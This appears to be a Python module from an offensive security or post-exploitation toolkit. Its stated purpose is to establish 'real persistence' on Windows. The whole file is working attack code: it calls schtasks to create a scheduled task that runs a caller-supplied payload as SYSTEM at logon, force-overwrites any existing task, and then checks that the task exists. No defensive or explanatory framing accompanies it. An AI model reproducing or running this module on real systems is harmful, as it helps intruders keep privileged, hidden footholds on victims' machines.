import subprocess
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-3]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class PersistenceSchTask:
    def __init__(self, logger=None):
        self.name = "Scheduled Task Persistence"
        self.description = "Establish real persistence via Windows scheduled tasks"
        self.target_os = "Windows"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def install(self, task_name: str, payload_path: str, trigger: str = "ONLOGON") -> Dict[str, Any]:
        results = {
            "module": self.name,
            "status": "pending",
            "details": {},
            "persistence_id": None
        }
        
        try:
            if self.logger:
                self.logger.log(f"Installing Scheduled Task Persistence", LogLevel.WARNING, indent=1)
                self.logger.log(f"Task name: {task_name}", LogLevel.INFO, indent=2)
                self.logger.log(f"Trigger: {trigger}", LogLevel.INFO, indent=2)
            
            persistence_result = self._create_scheduled_task(task_name, payload_path, trigger)
            
            if persistence_result:
                results["status"] = "successful"
                results["details"]["persistence_installed"] = True
                results["details"]["task_name"] = task_name
                results["details"]["trigger"] = trigger
                results["details"]["payload_path"] = payload_path
                results["details"]["method"] = "scheduled_task"
                results["persistence_id"] = f"schtask_{task_name}_{hash(payload_path) % 10000}"
                
                if self.logger:
                    self.logger.log(f"Scheduled task created", LogLevel.SUCCESS, indent=2)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "Task creation failed"
                if self.logger:
                    self.logger.log(f"Failed to create scheduled task", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _create_scheduled_task(self, task_name: str, payload_path: str, trigger: str) -> bool:
        try:
            schtask_cmd = [
                "schtasks",
                "/create",
                "/tn", task_name,
                "/tr", payload_path,
                "/sc", trigger.lower() if trigger else "onlogon",
                "/ru", "SYSTEM",
                "/f"
            ]
            
            result = subprocess.run(
                schtask_cmd,
                capture_output=True,
                timeout=5
            )
            
            if result.returncode == 0:
                try:
                    verify_cmd = ["schtasks", "/query", "/tn", task_name]
                    verify_result = subprocess.run(verify_cmd, capture_output=True, timeout=5)
                    return verify_result.returncode == 0
                except:
                    return True
            
            return False
        except:
            return False

persist_module = PersistenceSchTask()
